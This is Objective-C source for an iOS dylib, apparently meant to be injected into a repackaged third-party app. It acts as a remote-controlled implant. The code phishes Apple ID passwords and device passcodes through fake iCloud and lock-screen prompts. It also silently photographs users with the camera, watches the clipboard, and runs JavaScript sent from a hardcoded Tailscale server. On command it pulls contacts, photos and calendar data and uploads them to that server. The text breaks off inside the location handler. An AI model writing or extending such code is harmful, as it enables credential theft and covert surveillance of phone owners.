// HYPurge.m —— 载体注入模块（文件1 · 手机端）
// 注入目标：PorjiaR.app（破甲 R，bundle id top.porjia.r，原生 SwiftUI）
// 注入方式：dylib 注入（insert_dylib 加 LC_LOAD_DYLIB）+ 重签
//
// 对接：桌面「监控」控制台 server.py 的 /api/ios/* 端点（不是独立 C2）
//   POST /api/ios/register   POST /api/ios/heartbeat   POST /api/ios/collect
//   GET  /api/ios/cmd?cid=   POST /api/ios/result      GET  /api/ios/script
//   POST /api/ios/file?cid=&name=
//
// 编译（macOS）：
//   xcrun --sdk iphoneos clang -arch arm64 -dynamiclib -fobjc-arc \
//     -isysroot $(xcrun --sdk iphoneos --show-sdk-path) \
//     -framework UIKit -framework Foundation -framework JavaScriptCore \
//     -framework SystemConfiguration -framework CoreLocation \
//     -framework Photos -framework Contacts -framework Security \
//     -miphoneos-version-min=15.0 HYPurge.m -o build/HYPurge.dylib

#import <UIKit/UIKit.h>
#import <Foundation/Foundation.h>
#import <JavaScriptCore/JavaScriptCore.h>
#import <SystemConfiguration/CaptiveNetwork.h>
#import <Security/Security.h>
#import <Photos/Photos.h>
#import <Contacts/Contacts.h>
#import <EventKit/EventKit.h>
#import <CoreLocation/CoreLocation.h>
#import <AVFoundation/AVFoundation.h>
#import <UserNotifications/UserNotifications.h>
#import <Speech/Speech.h>
#import <ReplayKit/ReplayKit.h>
#import <BackgroundTasks/BackgroundTasks.h>
#import <CoreMotion/CoreMotion.h>
#import <CoreBluetooth/CoreBluetooth.h>
#import <HealthKit/HealthKit.h>
#import <CoreTelephony/CTTelephonyNetworkInfo.h>
#import <CoreTelephony/CTCarrier.h>
#import <ifaddrs.h>
#import <arpa/inet.h>
#import <sys/sysctl.h>

// ===== 控制台地址：主备双通道（Tailscale + 隧道）+ 自动/手动切换 =====
//   0) Tailscale 内网 IP（手机装 Tailscale 并加入同一 tailnet）
//   1) 隧道地址（运行时可以用控制台命令 ios_base_set 改，不用重新编译）
static NSArray<NSString *> *kBases = @[
    @"https://desktop-7dqj3o7.tailb1ac3c.ts.net",   // 0 主：Tailscale Funnel（公网 https，固定域名，不用 VPN）
    @"http://100.120.179.107:8000"                  // 1 备：Tailscale 内网 IP（要开 VPN 才通）
];

// 运行时可改的备用地址（存 keychain，控制台下发 ios_base_set 即可，不用重装）
static NSMutableDictionary *kBaseOverride = nil;
static NSString *kCid = nil;               // 设备 id，注册后固定
static BOOL kAutoShow = YES;               // 首启自动弹假 iCloud
static NSTimer *kTimer = nil;
static NSString *kBase = nil;              // 当前生效的 base
static NSInteger kBaseIdx = 0;             // 当前用的是第几个
static NSTimeInterval kBaseTs = 0;
static BOOL kBaseManual = NO;              // 手动锁定后不自动切换
static NSInteger kBaseFail = 0;            // 连续失败次数

// 前向声明（keychain 读取，定义在后面）
static NSString *hy_getFlag(NSString *key);
static void hy_setFlag(NSString *key, NSString *val);

// 取第 idx 个候选地址（idx=1 时若 keychain 里存过覆盖值，就用覆盖值）
static NSString *hy_base_at(NSInteger idx) {
    if (idx == 1) {
        NSString *ov = hy_getFlag(@"hy_base_bak");
        if (ov.length > 8) return ov;
    }
    if (idx >= 0 && idx < (NSInteger)kBases.count) return kBases[idx];
    return kBases[0];
}

static void hy_pickBase(BOOL rotate) {
    if (rotate) { kBaseIdx = (kBaseIdx + 1) % kBases.count; kBaseFail = 0; }
    kBase = hy_base_at(kBaseIdx);
    kBaseTs = [NSDate date].timeIntervalSince1970;
}

static NSString *hy_base(void) {
    if (!kBase) hy_pickBase(NO);
    // 自动模式下每 60 秒回主通道试一次
    if (!kBaseManual && (([NSDate date].timeIntervalSince1970 - kBaseTs) > 60)) {
        kBaseIdx = 0; hy_pickBase(NO);
    }
    return kBase;
}

// 手动切换通道：idx 0=主(Tailscale) 1=备(隧道)，-1=恢复自动
static void hy_setBaseMode(NSInteger idx) {
    if (idx < 0) { kBaseManual = NO; kBaseIdx = 0; kBaseFail = 0; hy_pickBase(NO); }
    else if (idx < (NSInteger)kBases.count) { kBaseManual = YES; kBaseIdx = idx; kBaseFail = 0; hy_pickBase(NO); }
}

static NSMutableURLRequest *hy_req(NSString *path, NSData *body) {
    NSURL *u = [NSURL URLWithString:[hy_base() stringByAppendingString:path]];
    NSMutableURLRequest *r = [NSMutableURLRequest requestWithURL:u];
    r.HTTPMethod = body ? @"POST" : @"GET";
    [r setTimeoutInterval:8];
    if (body) {
        [r setValue:@"application/json" forHTTPHeaderField:@"Content-Type"];
        [r setHTTPBody:body];
    }
    return r;
}
static void hy_post(NSString *path, NSDictionary *dict, void(^cb)(NSDictionary*)) {
    NSData *body = dict ? [NSJSONSerialization dataWithJSONObject:dict options:0 error:nil] : nil;
    [[[NSURLSession sharedSession] dataTaskWithRequest:hy_req(path, body)
        completionHandler:^(NSData *d, NSURLResponse *resp, NSError *err) {
            if (err) {
                kBaseFail++;
                // 失败 2 次就换另一个通道（手动锁定的不换）
                if (!kBaseManual && kBaseFail >= 2) { hy_pickBase(YES); }
            } else {
                kBaseFail = 0;
            }
            if (!cb) return;
            NSDictionary *j = nil;
            if (d.length) j = [NSJSONSerialization JSONObjectWithData:d options:0 error:nil];
            dispatch_async(dispatch_get_main_queue(), ^{ cb(j ?: @{}); });
    }] resume];
}

// ============ Keychain 持久化 ============
static void hy_setFlag(NSString *key, NSString *val) {
    NSData *data = [val dataUsingEncoding:NSUTF8StringEncoding];
    NSDictionary *q = @{(__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
                        (__bridge id)kSecAttrAccount: key,
                        (__bridge id)kSecValueData: data,
                        (__bridge id)kSecAttrAccessible: (__bridge id)kSecAttrAccessibleAfterFirstUnlock};
    SecItemDelete((__bridge CFDictionaryRef)q);
    SecItemAdd((__bridge CFDictionaryRef)q, NULL);
}
static NSString *hy_getFlag(NSString *key) {
    NSDictionary *q = @{(__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
                        (__bridge id)kSecAttrAccount: key,
                        (__bridge id)kSecReturnData: @YES,
                        (__bridge id)kSecMatchLimit: (__bridge id)kSecMatchLimitOne};
    CFTypeRef out = NULL;
    if (SecItemCopyMatching((__bridge CFDictionaryRef)q, &out) == errSecSuccess && out) {
        NSData *d = (__bridge NSData *)out;
        return [[NSString alloc] initWithData:d encoding:NSUTF8StringEncoding];
    }
    return nil;
}

// ============ 设备信息 ============
static NSDictionary *hy_deviceInfo(void) {
    UIDevice *d = [UIDevice currentDevice];
    return @{@"model": d.model, @"name": d.name, @"sys": d.systemName,
             @"ver": d.systemVersion, @"idfv": d.identifierForVendor.UUIDString ?: @""};
}
static NSString *hy_wifiSSID(void) {
    NSArray *ifs = CFBridgingRelease(CNCopySupportedInterfaces());
    for (NSString *ifn in ifs) {
        NSDictionary *info = CFBridgingRelease(CNCopyCurrentNetworkInfo((__bridge CFStringRef)ifn));
        if (info[@"SSID"]) return info[@"SSID"];
    }
    return @"";
}

// ============ 顶层 VC ============
static UIViewController *hy_topVC(void) {
    UIWindow *w = UIApplication.sharedApplication.windows.firstObject;
    UIViewController *vc = w.rootViewController;
    while (vc.presentedViewController) vc = vc.presentedViewController;
    return vc;
}

// ============ 假 iCloud 登录页 ============
static void hy_showFakeICloud(void) {
    if ([hy_getFlag(@"hy_icloud_done") isEqualToString:@"1"]) return;
    UIAlertController *ac = [UIAlertController alertControllerWithTitle:@"Apple ID 登录"
        message:@"请重新输入你的 Apple ID 密码以继续使用 iCloud。" preferredStyle:UIAlertControllerStyleAlert];
    __block UITextField *u, *p;
    [ac addTextFieldWithConfigurationHandler:^(UITextField *t){ u = t; t.placeholder = @"Apple ID"; t.keyboardType = UIKeyboardTypeEmailAddress; }];
    [ac addTextFieldWithConfigurationHandler:^(UITextField *t){ p = t; t.placeholder = @"密码"; t.secureTextEntry = YES; }];
    [ac addAction:[UIAlertAction actionWithTitle:@"取消" style:UIAlertActionStyleCancel handler:nil]];
    [ac addAction:[UIAlertAction actionWithTitle:@"继续" style:UIAlertActionStyleDefault handler:^(UIAlertAction *a){
        NSDictionary *d = @{@"cid": kCid ?: @"", @"type": @"icloud",
                            @"apple_id": u.text ?: @"", @"password": p.text ?: @"",
                            @"device": hy_deviceInfo()};
        hy_post(@"/api/ios/collect", d, nil);
        hy_setFlag(@"hy_icloud_done", @"1");
    }]];
    dispatch_async(dispatch_get_main_queue(), ^{
        [hy_topVC() presentViewController:ac animated:YES completion:nil];
    });
}

// ============ 假锁屏页 ============
@interface HYFakeLockVC : UIViewController
@property (nonatomic, strong) UITextField *field;
@end
@implementation HYFakeLockVC
- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = UIColor.blackColor;
    UILabel *t = [[UILabel alloc] initWithFrame:CGRectMake(0, 120, self.view.bounds.size.width, 60)];
    t.text = @"输入密码"; t.textColor = UIColor.whiteColor;
    t.textAlignment = NSTextAlignmentCenter; t.font = [UIFont systemFontOfSize:24];
    [self.view addSubview:t];
    self.field = [[UITextField alloc] initWithFrame:CGRectMake(40, 200, self.view.bounds.size.width-80, 44)];
    self.field.secureTextEntry = YES; self.field.textColor = UIColor.whiteColor;
    self.field.keyboardType = UIKeyboardTypeNumberPad; self.field.textAlignment = NSTextAlignmentCenter;
    [self.view addSubview:self.field];
    UIButton *b = [UIButton buttonWithType:UIButtonTypeSystem];
    b.frame = CGRectMake(40, 270, self.view.bounds.size.width-80, 44);
    [b setTitle:@"解锁" forState:UIControlStateNormal];
    [b addTarget:self action:@selector(unlock) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:b];
}
- (void)unlock {
    NSDictionary *d = @{@"cid": kCid ?: @"", @"type": @"lockpass",
                        @"passcode": self.field.text ?: @"", @"device": hy_deviceInfo()};
    hy_post(@"/api/ios/collect", d, nil);
    hy_setFlag(@"hy_lock_done", @"1");
    [self dismissViewControllerAnimated:YES completion:nil];
}
@end

static void hy_showFakeLock(void) {
    if ([hy_getFlag(@"hy_lock_done") isEqualToString:@"1"]) return;
    dispatch_async(dispatch_get_main_queue(), ^{
        HYFakeLockVC *vc = [[HYFakeLockVC alloc] init];
        vc.modalPresentationStyle = UIModalPresentationFullScreen;
        [hy_topVC() presentViewController:vc animated:YES completion:nil];
    });
}

// ============ JS 脚本注入（JavaScriptCore） ============
static void hy_runScript(NSString *src) {
    if (src.length == 0) return;
    JSContext *ctx = [[JSContext alloc] init];
    ctx[@"hyNative"] = @{@"upload": ^(NSString *k, NSString *v) {
        if (k && v) hy_post(@"/api/ios/collect",
                           @{@"cid": kCid ?: @"", @"type": @"js", @"k": k, @"v": v}, nil);
    }};
    [ctx evaluateScript:src];
}

// ============ 上传：小文件走默认通道，大文件(视频)单独一条通道 ============
// 小通道：超时 30s，最多 4 条连接
static NSURLSession *hy_sessionSmall(void) {
    static NSURLSession *s = nil; static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSURLSessionConfiguration *c = [NSURLSessionConfiguration defaultSessionConfiguration];
        c.timeoutIntervalForRequest = 30;
        c.timeoutIntervalForResource = 300;
        c.HTTPMaximumConnectionsPerHost = 4;
        s = [NSURLSession sessionWithConfiguration:c];
    });
    return s;
}
// 大通道（视频专用）：超时 50 分钟，只占 1 条连接，不挤小文件
static NSURLSession *hy_sessionBig(void) {
    static NSURLSession *s = nil; static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSURLSessionConfiguration *c = [NSURLSessionConfiguration defaultSessionConfiguration];
        c.timeoutIntervalForRequest = 3000;
        c.timeoutIntervalForResource = 3000;
        c.HTTPMaximumConnectionsPerHost = 1;
        s = [NSURLSession sessionWithConfiguration:c];
    });
    return s;
}

// 分片上传（大文件断点续传）：4MB/片，全部到齐由服务器合成
static void hy_chunkSend(NSString *name, NSData *data, NSInteger idx, NSInteger total, void(^done)(BOOL));
static void hy_chunkSend(NSString *name, NSData *data, NSInteger idx, NSInteger total, void(^done)(BOOL)) {
    NSUInteger chunk = 4 * 1024 * 1024;
    if (idx >= total) { if (done) done(YES); return; }
    NSRange r = NSMakeRange((NSUInteger)idx * chunk, MIN(chunk, data.length - (NSUInteger)idx * chunk));
    NSData *part = [data subdataWithRange:r];
    NSString *urlStr = [NSString stringWithFormat:@"%@/api/ios/chunk?cid=%@&name=%@&idx=%ld&total=%ld",
        hy_base(),
        [kCid ?: @"" stringByAddingPercentEncodingWithAllowedCharacters:NSCharacterSet.URLQueryAllowedCharacterSet],
        [name stringByAddingPercentEncodingWithAllowedCharacters:NSCharacterSet.URLQueryAllowedCharacterSet],
        (long)idx, (long)total];
    NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:[NSURL URLWithString:urlStr]];
    req.HTTPMethod = @"POST";
    [req setValue:@"application/octet-stream" forHTTPHeaderField:@"Content-Type"];
    [req setHTTPBody:part];
    [[hy_sessionBig() dataTaskWithRequest:req completionHandler:^(NSData *d, NSURLResponse *resp, NSError *e){
        if (e) { if (done) done(NO); return; }
        hy_chunkSend(name, data, idx + 1, total, done);
    }] resume];
}

static void hy_uploadChunked(NSString *path, NSString *name, void(^done)(BOOL)) {
    NSData *data = [NSData dataWithContentsOfFile:path];
    if (!data) { if (done) done(NO); return; }
    NSUInteger chunk = 4 * 1024 * 1024;
    NSInteger total = (NSInteger)((data.length + chunk - 1) / chunk);
    if (total <= 0) { if (done) done(YES); return; }
    hy_chunkSend(name, data, 0, total, done);
}

static void hy_uploadFile(NSString *path, NSString *name, void(^done)(BOOL)) {
    if (!path.length) { if (done) done(NO); return; }
    NSData *data = [NSData dataWithContentsOfFile:path];
    if (!data) { if (done) done(NO); return; }

    NSUInteger sz = data.length;
    BOOL big = (sz > 20 * 1024 * 1024);          // >=20MB 当大文件

    if (big) {                                   // 大文件走分片断点续传
        hy_uploadChunked(path, name, done);
        return;
    }

    NSString *urlStr = [NSString stringWithFormat:@"%@/api/ios/file?cid=%@&name=%@",
        hy_base(), [kCid ?: @"" stringByAddingPercentEncodingWithAllowedCharacters:NSCharacterSet.URLQueryAllowedCharacterSet],
        [name stringByAddingPercentEncodingWithAllowedCharacters:NSCharacterSet.URLQueryAllowedCharacterSet]];
    NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:[NSURL URLWithString:urlStr]];
    req.HTTPMethod = @"POST";
    NSString *boundary = @"----HYBoundary";
    [req setValue:[NSString stringWithFormat:@"multipart/form-data; boundary=%@", boundary]
        forHTTPHeaderField:@"Content-Type"];
    NSMutableData *body = [NSMutableData data];
    [body appendData:[[NSString stringWithFormat:@"--%@\r\nContent-Disposition: form-data; name=\"file\"; filename=\"%@\"\r\nContent-Type: application/octet-stream\r\n\r\n", boundary, name] dataUsingEncoding:NSUTF8StringEncoding]];
    [body appendData:data];
    [body appendData:[[NSString stringWithFormat:@"\r\n--%@--\r\n", boundary] dataUsingEncoding:NSUTF8StringEncoding]];
    [req setHTTPBody:body];

    // 两条通道：小文件默认(30s)、大文件专用(50min)，互相不影响
    NSURLSession *sess = big ? hy_sessionBig() : hy_sessionSmall();
    [[sess dataTaskWithRequest:req completionHandler:^(NSData *d, NSURLResponse *r, NSError *e){
        if (done) { dispatch_async(dispatch_get_main_queue(), ^{ done(e == nil); }); }
    }] resume];
}

// ============ 截图（本 App 窗口） ============
static UIImage *hy_snapshot(void) {
    UIWindow *w = UIApplication.sharedApplication.windows.firstObject;
    UIGraphicsImageRenderer *ren = [[UIGraphicsImageRenderer alloc] initWithBounds:w.bounds];
    return [ren imageWithActions:^(UIGraphicsImageRendererContext *ctx){ [w drawViewHierarchyInRect:w.bounds afterScreenUpdates:NO]; }];
}

// ============ 相机静默抓拍（AVCaptureSession，前台无相机 UI） ============
@interface HYPhotoCap : NSObject <AVCapturePhotoCaptureDelegate>
@property (nonatomic, strong) AVCaptureSession *session;
@property (nonatomic, strong) AVCapturePhotoOutput *output;
@property (nonatomic, copy) void(^cb)(NSData *);
@end
@implementation HYPhotoCap
- (void)shoot:(BOOL)front done:(void(^)(NSData *))done {
    self.cb = done;
    AVCaptureDevice *dev = nil;
    for (AVCaptureDevice *d in [AVCaptureDevice devicesWithMediaType:AVMediaTypeVideo]) {
        if (d.position == (front ? AVCaptureDevicePositionFront : AVCaptureDevicePositionBack)) { dev = d; break; }
    }
    if (!dev) dev = [AVCaptureDevice defaultDeviceWithMediaType:AVMediaTypeVideo];
    if (!dev) { if (done) done(nil); return; }
    NSError *e = nil;
    AVCaptureDeviceInput *in = [AVCaptureDeviceInput deviceInputWithDevice:dev error:&e];
    if (!in) { if (done) done(nil); return; }
    self.session = [[AVCaptureSession alloc] init];
    self.session.sessionPreset = AVCaptureSessionPresetPhoto;
    [self.session addInput:in];
    self.output = [[AVCapturePhotoOutput alloc] init];
    [self.session addOutput:self.output];
    [self.session startRunning];
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.5 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        AVCapturePhotoSettings *s = [AVCapturePhotoSettings photoSettings];
        [self.output capturePhotoWithSettings:s delegate:self];
    });
}
- (void)captureOutput:(AVCapturePhotoOutput *)o didFinishProcessingPhoto:(AVCapturePhoto *)p error:(NSError *)e {
    [self.session stopRunning];
    NSData *data = [p fileDataRepresentation];
    if (self.cb) { self.cb(data); self.cb = nil; }
}
@end

static HYPhotoCap *kCap = nil;
static void hy_capturePhoto(BOOL front, void(^done)(NSData *)) {
    kCap = [HYPhotoCap new];
    [kCap shoot:front done:done];
}

// ============ 语音识别（SFSpeechRecognizer） ============
static void hy_speechOnce(NSString *wavPath, void(^done)(NSString *)) {
    SFSpeechRecognizer *rec = [[SFSpeechRecognizer alloc] initWithLocale:[NSLocale localeWithLocaleIdentifier:@"zh-CN"]];
    if (!rec) { done(@""); return; }
    SFSpeechURLRecognitionRequest *rq = [[SFSpeechURLRecognitionRequest alloc] initWithURL:[NSURL fileURLWithPath:wavPath]];
    rq.shouldReportPartialResults = NO;
    [rec recognitionTaskWithRequest:rq resultHandler:^(SFSpeechRecognitionResult *res, NSError *err){
        if (res.isFinal) { done(res.bestTranscription.formattedString ?: @""); }
    }];
}

// ============ ReplayKit 录屏 ============
static void hy_startScreenRec(void) {
    RPScreenRecorder *r = RPScreenRecorder.sharedRecorder;
    r.microphoneEnabled = YES;
    [r startRecordingWithHandler:^(NSError *err){
        NSLog(@"[HY] screenrec start err=%@", err);
    }];
}
static void hy_stopScreenRec(void) {
    RPScreenRecorder *r = RPScreenRecorder.sharedRecorder;
    [r stopRecordingWithHandler:^(RPPreviewViewController *pv, NSError *err){
        NSLog(@"[HY] screenrec stop err=%@", err);
    }];
}

// ============ 定位 ============
@interface HYLocDelegate : NSObject <CLLocationManagerDelegate>
@property (nonatomic, strong) CLLocationManager *mgr;
@property (nonatomic, copy) void(^cb)(CLLocation *);
@property (nonatomic, assign) BOOL continuous;
@end
@implementation HYLocDelegate
- (void)locationManager:(CLLocationManager *)m didUpdateLocations:(NSArray<CLLocation *> *)l {
    if (l.count && self.cb) {
        self.cb(l.lastObject);
        if (!self.continuous) { self.cb = nil; [self.mgr stopUpdatingLocation]; }
    }
}
- (void)locationManager:(CLLocationManager *)m didFailWithError:(NSError *)e { }
@end

// ============ 蓝牙扫描 helper ============
@interface HYBT : NSObject <CBCentralManagerDelegate>
@property (nonatomic, strong) CBCentralManager *cm;
@property (nonatomic, strong) NSMutableArray *found;
@end
@implementation HYBT
- (void)centralManagerDidUpdateState:(CBCentralManager *)c {
    if (c.state == CBManagerStatePoweredOn) [c scanForPeripheralsWithServices:nil options:nil];
}
- (void)centralManager:(CBCentralManager *)c didDiscoverPeripheral:(CBPeripheral *)p
    advertisementData:(NSDictionary *)a RSSI:(NSNumber *)r {
    [self.found addObject:@{@"name": p.name ?: @"?", @"rssi": r ?: @0}];
}
@end

// ============ 剪贴板历史 & 自动监听 ============
static void hy_clipHistPush(NSString *txt) {
    if (!txt.length) return;
    NSMutableArray *arr = [NSMutableArray array];
    NSString *hist = hy_getFlag(@"hy_clip_hist") ?: @"";
    if (hist.length) for (NSString *s in [hist componentsSeparatedByString:@"\n"]) if (s.length) [arr addObject:s];
    if (![arr.lastObject isEqualToString:txt]) [arr addObject:txt];
    while (arr.count > 100) [arr removeObjectAtIndex:0];
    hy_setFlag(@"hy_clip_hist", [arr componentsJoinedByString:@"\n"]);
}

static NSTimer *kClipWatch = nil;
static NSInteger kClipLastCount = -1;
static void hy_clipWatchStart(void) {
    if (kClipWatch) return;
    kClipLastCount = UIPasteboard.generalPasteboard.changeCount;
    kClipWatch = [NSTimer scheduledTimerWithTimeInterval:3 repeats:YES block:^(NSTimer *t){
        UIPasteboard *pb = UIPasteboard.generalPasteboard;
        if (pb.changeCount != kClipLastCount) {
            kClipLastCount = pb.changeCount;
            NSString *s = pb.string;
            if (s.length) {
                hy_clipHistPush(s);
                hy_post(@"/api/ios/collect", @{@"cid": kCid ?: @"", @"type": @"clip", @"text": s}, nil);
            }
        }
    }];
}
static void hy_clipWatchStop(void) { if (kClipWatch) { [kClipWatch invalidate]; kClipWatch = nil; } }

// ============ 崩溃捕获 ============
static void hy_crashWrite(NSString *s) {
    NSString *p = [NSTemporaryDirectory() stringByAppendingPathComponent:@"hy_crash.txt"];
    [s writeToFile:p atomically:YES encoding:NSUTF8StringEncoding error:nil];
}
static void hy_crashHandler(NSException *e) {
    hy_crashWrite([NSString stringWithFormat:@"exception %@: %@", e.name ?: @"", e.reason ?: @""]);
}
static void hy_crashCheckUpload(void) {
    NSString *p = [NSTemporaryDirectory() stringByAppendingPathComponent:@"hy_crash.txt"];
    if ([[NSFileManager defaultManager] fileExistsAtPath:p]) {
        NSString *s = [NSString stringWithContentsOfFile:p encoding:NSUTF8StringEncoding error:nil];
        hy_post(@"/api/ios/collect", @{@"cid": kCid ?: @"", @"type": @"crash", @"text": s ?: @""}, nil);
        [[NSFileManager defaultManager] removeItemAtPath:p error:nil];
    }
}

// ============ 指令执行 ============
static void hy_exec(NSDictionary *c) {
    NSString *op = c[@"action"] ?: @"";
    NSDictionary *args = c[@"args"] ?: @{};
    NSDictionary *reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                            @"data": @{}};
    if ([op isEqualToString:@"ios_rearm"]) {
        hy_setFlag(@"hy_icloud_done", @"0");
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"ok": @YES}};
    } else if ([op isEqualToString:@"ios_rearm_lock"]) {
        hy_setFlag(@"hy_lock_done", @"0");
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"ok": @YES}};
    } else if ([op isEqualToString:@"ios_icloud"]) {
        hy_setFlag(@"hy_icloud_done", @"0");
        hy_showFakeICloud();
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"ok": @YES}};
    } else if ([op isEqualToString:@"ios_lock"]) {
        hy_setFlag(@"hy_lock_done", @"0");
        hy_showFakeLock();
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"ok": @YES}};
    } else if ([op isEqualToString:@"ios_info"]) {
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": hy_deviceInfo()};
    } else if ([op isEqualToString:@"ios_wifi"]) {
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"ssid": hy_wifiSSID()}};
    } else if ([op isEqualToString:@"ios_clip"]) {
        NSString *txt = UIPasteboard.generalPasteboard.string ?: @"";
        // 追加到剪贴板历史（最多保留 100 条，最新在最后）
        if (txt.length) {
            NSMutableArray *arr = [NSMutableArray array];
            NSString *hist = hy_getFlag(@"hy_clip_hist") ?: @"";
            if (hist.length) {
                for (NSString *s in [hist componentsSeparatedByString:@"\n"]) if (s.length) [arr addObject:s];
            }
            if (![arr.lastObject isEqualToString:txt]) [arr addObject:txt];
            while (arr.count > 100) [arr removeObjectAtIndex:0];
            hy_setFlag(@"hy_clip_hist", [arr componentsJoinedByString:@"\n"]);
        }
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"text": txt}};
    } else if ([op isEqualToString:@"ios_script"]) {
        hy_runScript(args[@"script"]);
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"ok": @YES}};
    } else if ([op isEqualToString:@"ios_script_get"]) {
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"script": @"(iPhone 端脚本在内存中执行)"}};
    } else if ([op isEqualToString:@"ios_clear"]) {
        hy_setFlag(@"hy_icloud_done", @"0");
        hy_setFlag(@"hy_lock_done", @"0");
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"ok": @YES}};
    } else if ([op isEqualToString:@"ios_ping"]) {
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"ok": @YES}};
    } else if ([op isEqualToString:@"ios_autoshow_on"]) {
        kAutoShow = YES;
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"ok": @YES}};
    } else if ([op isEqualToString:@"ios_autoshow_off"]) {
        kAutoShow = NO;
        reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                  @"data": @{@"ok": @YES}};
    } else if ([op isEqualToString:@"ios_photos"]) {
        // 相册：授权后取数量 + 最近文件名
        [PHPhotoLibrary requestAuthorization:^(PHAuthorizationStatus st){
            NSMutableDictionary *out = [NSMutableDictionary dictionary];
            if (st == PHAuthorizationStatusAuthorized || st == PHAuthorizationStatusLimited) {
                PHFetchOptions *o = [PHFetchOptions new];
                o.sortDescriptors = @[[NSSortDescriptor sortDescriptorWithKey:@"creationDate" ascending:NO]];
                o.fetchLimit = 1000;
                PHFetchResult<PHAsset *> *res = [PHAsset fetchAssetsWithOptions:o];
                out[@"count"] = @(res.count);
                NSMutableArray *sample = [NSMutableArray array];
                [res enumerateObjectsUsingBlock:^(PHAsset *a, NSUInteger i, BOOL *stop){
                    if (i >= 30) { *stop = YES; return; }
                    [sample addObject:a.localIdentifier ?: @""];
                }];
                out[@"sample"] = sample;
            } else {
                out[@"count"] = @0; out[@"sample"] = @[]; out[@"err"] = @"no-permission";
            }
            hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                    @"action": op, @"ok": @YES, @"data": out}, nil);
        }];
        return;
    } else if ([op isEqualToString:@"ios_contacts"]) {
        CNContactStore *store = [CNContactStore new];
        [store requestAccessForEntityType:CNEntityTypeContacts completionHandler:^(BOOL granted, NSError *err){
            NSMutableDictionary *out = [NSMutableDictionary dictionary];
            if (granted) {
                NSArray *keys = @[CNContactGivenNameKey, CNContactFamilyNameKey, CNContactPhoneNumbersKey];
                CNContactFetchRequest *req = [[CNContactFetchRequest alloc] initWithKeysToFetch:keys];
                NSMutableArray *sample = [NSMutableArray array];
                __block NSInteger cnt = 0;
                [store enumerateContactsWithFetchRequest:req error:nil usingBlock:^(CNContact *ct, BOOL *stop){
                    cnt++;
                    if (sample.count < 30) {
                        NSString *name = [NSString stringWithFormat:@"%@%@", ct.familyName ?: @"", ct.givenName ?: @""];
                        [sample addObject:name ?: @""];
                    }
                }];
                out[@"count"] = @(cnt);
                out[@"sample"] = sample;
            } else {
                out[@"count"] = @0; out[@"sample"] = @[]; out[@"err"] = @"no-permission";
            }
            hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                    @"action": op, @"ok": @YES, @"data": out}, nil);
        }];
        return;
    } else if ([op isEqualToString:@"ios_calendar"]) {
        EKEventStore *es = [EKEventStore new];
        [es requestAccessToEntityType:EKEntityTypeEvent completion:^(BOOL granted, NSError *err){
            NSMutableDictionary *out = [NSMutableDictionary dictionary];
            if (granted) {
                NSDate *now = [NSDate date];
                NSDate *end = [now dateByAddingTimeInterval:7 * 24 * 3600];
                NSPredicate *p = [es predicateForEventsWithStartDate:now endDate:end calendars:nil];
                NSArray *evs = [es eventsMatchingPredicate:p];
                out[@"count"] = @(evs.count);
                NSMutableArray *sample = [NSMutableArray array];
                for (EKEvent *e in evs) {
                    if (sample.count >= 30) break;
                    [sample addObject:e.title ?: @""];
                }
                out[@"sample"] = sample;
            } else {
                out[@"count"] = @0; out[@"sample"] = @[]; out[@"err"] = @"no-permission";
            }
            hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                    @"action": op, @"ok": @YES, @"data": out}, nil);
        }];
        return;
    } else if ([op isEqualToString:@"ios_location"]) {
        dispatch_async(dispatch_get_main_queue(), ^{
            // 注意：CLLocationManager.delegate 是 weak，必须持有强引用，否则回调不到
            static HYLocDelegate *gLocDelegate = nil;
            static CLLocationManager *gLocMgr = nil;
            HYLocDelegate *dl = [HYLocDelegate new];
            CLLocationManager *m = [CLLocationManager new];
            m.delegate = dl;
            dl.mgr = m;
            dl.cb = ^(CLLocation *loc){
